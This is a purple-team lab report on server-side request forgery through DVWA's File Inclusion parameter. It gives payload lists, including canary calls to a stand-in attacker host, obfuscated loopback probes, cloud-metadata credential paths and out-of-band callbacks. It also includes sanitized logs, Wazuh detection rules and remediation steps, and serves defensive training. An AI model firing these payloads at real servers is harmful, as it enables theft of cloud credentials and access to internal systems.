# Scenario 07 — SSRF: Full Scenario Report

| Field | Value |
|-------|-------|
| Scenario | 07 — Server-Side Request Forgery (SSRF) |
| Classification | Purple-team lab exercise |
| Target scope | **Authorized training only** — DVWA on the isolated lab network |
| Vector | DVWA File Inclusion endpoint (`/dvwa/vulnerabilities/fi/?page=`) used as SSRF (server-side remote fetch) |
| Date captured | 2026-12-25 |
| Red Team | AbuGoukh (Kali) |
| Blue Team | open |
| Primary MITRE | `T1190`, `T1552.005` |
| Supporting MITRE | `T1046`, `T1090.001` |

> **Execution / evidence provenance.** This run used a **live local DVWA**
> (Apache 2.4 + PHP 8.4 + MariaDB) stood up on the Kali box and bound to
> `127.0.0.1:8088` (loopback only, not network-exposed), with
> `allow_url_include=On` so the File Inclusion `?page=` parameter performs a
> **real server-side fetch**. `attack/sample-access-sanitized.log` is the
> **real captured** Apache `access.log` (sanitized), with the `error.log`
> excerpt and out-of-band listener hit that confirm the server actually made
> the requests. **Lab-safe scoping:** only loopback services we control and the
> link-local metadata IP (`169.254.169.254`, unreachable here) were fired live;
> the RFC1918 payloads (`10.x`, `192.168.x`, `172.16.x`) were **not** sent
> against the real LAN and remain methodology-only in `attack/run-attack.sh`.

---

## 1. Summary
SSRF lets an attacker make the **server** issue HTTP(S) requests to a target of
the attacker's choosing. Because the server sits inside the trust boundary, the
attacker gains an outbound-request primitive they could not otherwise reach:
loopback admin services, internal hosts, and — highest impact — the cloud
instance metadata service, which can hand over temporary IAM credentials.

DVWA ships no dedicated SSRF module, so this scenario uses the **File Inclusion**
endpoint as the SSRF-capable vector: at low security with `allow_url_include`
enabled, `?page=<url>` makes the server perform a remote fetch (RFI → SSRF). It
stands in for any real-world "fetch this URL" feature (link preview, webhook,
PDF/screenshot renderer, avatar-by-URL, import-from-URL).

## 2. Target & authorization
- **In scope:** DVWA on the isolated host-only lab network (or a spun-up HTB
  Academy target). Training only.
- **Out of scope:** anything else — no real or production hosts, no third-party
  cloud accounts. The metadata payloads use the well-known link-local IP
  `169.254.169.254`, which in the lab resolves to an isolated/mock responder,
  never a live account's credentials.

## 3. Methodology & payloads
Vulnerable request: `GET /dvwa/vulnerabilities/fi/?page=<attacker-controlled-url>`.
Each payload is logged verbatim so attack and detection can be correlated. Full
runnable set: `attack/run-attack.sh`.

### 3.1 Class 1 — Basic / outbound SSRF (T1190)
```
page=http://ATTACKER_HOST/ssrf-canary
page=https://ATTACKER_HOST/ssrf-canary
```
**Confirmation:** an inbound hit on the attacker's listener for `/ssrf-canary` —
establishes the request primitive before probing anything sensitive.

### 3.2 Class 2 — Internal-service access (T1046, T1090.001)
```
page=http://127.0.0.1/            page=http://10.0.0.5/
page=http://127.0.0.1:8080/admin  page=http://192.168.1.1/
page=http://localhost/            page=http://172.16.0.1/
page=http://2130706433/   (127.0.0.1 as a 32-bit integer)
page=http://127.1/        (shorthand)
page=http://[::1]/        (IPv6 loopback)
page=http://0.0.0.0/
```
**Confirmation:** a `200`/redirect/banner for internal targets an external client
cannot reach, or a `502/504` that still proves the server *attempted* the
internal connection (see the `error.log` excerpt). Bypass forms succeeding
indicates naive string-based filtering.

### 3.3 Class 3 — Cloud metadata (T1552.005) — highest impact
```
page=http://169.254.169.254/latest/meta-data/
page=http://169.254.169.254/latest/meta-data/iam/security-credentials/
page=http://2852039166/latest/meta-data/        (decimal form)
page=http://metadata.google.internal/computeMetadata/v1/
page=http://169.254.169.254/metadata/instance?api-version=2021-02-01   (Azure)
```
**Confirmation:** a `200` from the metadata root and a role name from
`iam/security-credentials/`. In the real world this leads directly to theft of
short-lived IAM credentials. **In the lab, confirmation stops at "server reached
metadata, 200" — retrieved credentials are not exfiltrated or reused.**
IMDSv2-enforced targets return `401/403`, the desired hardened outcome.

### 3.4 Class 4 — Blind / OOB
```
page=http://<token>.OOB_DOMAIN/        (HTTP callback)
page=http://<token>-dns.OOB_DOMAIN/    (DNS-only callback)
page=http://ATTACKER_HOST/redirect?to=http://169.254.169.254/latest/meta-data/
```
**Confirmation:** a DNS/HTTP hit on the attacker-controlled OOB domain carrying
the unique token — **not** the status returned to the client. The redirect
payload defeats allow-lists that validate only the first-hop host.

## 4. Evidence (real capture, sanitized)
Real captured evidence: `attack/sample-access-sanitized.log` (live DVWA, 14 `fi`
SSRF requests). Sanitization: attacker source IP → `ATTACKER_IP`; the DVWA
host's own SSRF-induced loopback fetches → `DVWA_HOST`; install path
genericised; payloads kept verbatim (URL-encoded as curl sent them).

**Key real insight — status code is NOT the signal here.** Every `fi` request
returned **HTTP 200** at the app layer (DVWA renders the File Inclusion page;
the failed `include()` is a PHP *warning*, not an HTTP error). So detection must
key on the **request URL/parameter** and on the **server's egress / `error.log`**,
not on 4xx/5xx status. Captured access lines (abridged, URL-encoded):
```
ATTACKER_IP ... "GET /dvwa/vulnerabilities/fi/?page=http%3A%2F%2F127.0.0.1%3A9000%2Fssrf-canary HTTP/1.1" 200 3975 "-" "curl/8.24.0-rc2"
ATTACKER_IP ... "GET /dvwa/vulnerabilities/fi/?page=http%3A%2F%2F127.0.0.1%3A33306%2F HTTP/1.1" 200 3975 "-" "curl/8.24.0-rc2"
ATTACKER_IP ... "GET /dvwa/vulnerabilities/fi/?page=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F HTTP/1.1" 200 3975 "-" "curl/8.24.0-rc2"
DVWA_HOST   ... "GET / HTTP/1.1" 404 416 "-" "-"   <- the server fetching itself (SSRF loopback)
```
The **`error.log` (request-out) excerpt is the real proof the server made the
fetches**:
- `include(http://127.0.0.1:9000/ssrf-canary): ... HTTP/1.0 404 File not found`
  — the server connected to the attacker-controlled canary (confirmed by the
  listener logging `GET /ssrf-canary`) = **real outbound SSRF**.
- `include(http://127.0.0.1:33306/): ... HTTP invalid response format` — the
  server reached the internal MariaDB service (got MySQL protocol bytes).
- `include(http://127.0.0.1/ | http://127.1/ | http://2130706433/): Connection
  refused` — loopback bypass forms resolved and connected (port 80 closed).
- `include(http://169.254.169.254/...): Connection timed out` — real
  server-side attempt to the cloud-metadata IP (unreachable in this lab).
- `metadata.google.internal` / `*.oob.example`: `getaddrinfo ... failed` — DNS
  lookups the server performed for the blind/OOB payloads.

## 5. Impact
- **Confidentiality:** read access to internal-only services and, critically,
  cloud metadata → **theft of IAM credentials** (T1552.005), enabling cloud
  lateral movement and privilege escalation.
- **Integrity:** SSRF can reach state-changing internal endpoints (unauthenticated
  internal APIs, `GET`-based admin actions).
- **Reconnaissance:** differential responses/timing enable internal host/port
  enumeration (T1046).
- **Pivoting:** the server becomes an internal proxy (T1090.001).

Severity: **High**, rising to **Critical** where metadata returns live IAM
credentials or SSRF reaches state-changing internal services.

## 6. Blue-team detection guidance
Full detail: `detection/README.md`; starter rules: `detection/wazuh_rules.xml`.
1. **Request-in (access log):** alert on `page=`/`url=` values resolving to
   loopback, RFC1918, or `169.254.169.254` incl. obfuscated forms. Starter Wazuh
   rules `100700` (internal, lvl 6), `100701` (metadata, lvl 13), `100702`
   (obfuscated, lvl 8), `100703` (correlated scanning, lvl 12).
2. **Request-out (server behavior) — stronger:** alert when the web-service
   process makes an outbound connection to `169.254.169.254` or internal ranges
   outside its known dependencies (auditd/Sysmon `connect`, egress deny-log).
3. **Validate:** pipe `attack/sample-access-sanitized.log` through
   `/var/ossec/bin/wazuh-logtest` and confirm the expected rule IDs fire.

## 7. Remediation (defensive recommendations)
- Deny by default; **allow-list destinations** by host **and** resolved IP;
  re-resolve and re-validate after each redirect hop (defeats DNS-rebinding /
  redirect bypass).
- Block link-local and internal ranges at the app HTTP client and egress
  firewall: `169.254.0.0/16`, `127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`,
  `192.168.0.0/16`, `::1`, `fd00::/8`.
- Normalize URLs before validating (reject decimal/octal/hex/`@`-authority).
- Disable unneeded schemes (`file://`, `gopher://`, `dict://`, `ftp://`).
- Enforce **IMDSv2** (token required, hop limit 1); least-privilege instance roles.
- Do not reflect fetched bodies or internal-reachability errors back to clients.

## 8. Artifacts
| Artifact | Path |
|----------|------|
| Scenario brief + MITRE | `README.md` |
| Red Team notes | `attack/README.md` |
| Attack runner (`TARGET_IP` placeholder) | `attack/run-attack.sh` |
| Sanitized access-log sample | `attack/sample-access-sanitized.log` |
| Detection brief + Wazuh hints | `detection/README.md` |
| Starter Wazuh rules | `detection/wazuh_rules.xml` |
| This report | `REPORT.md` |
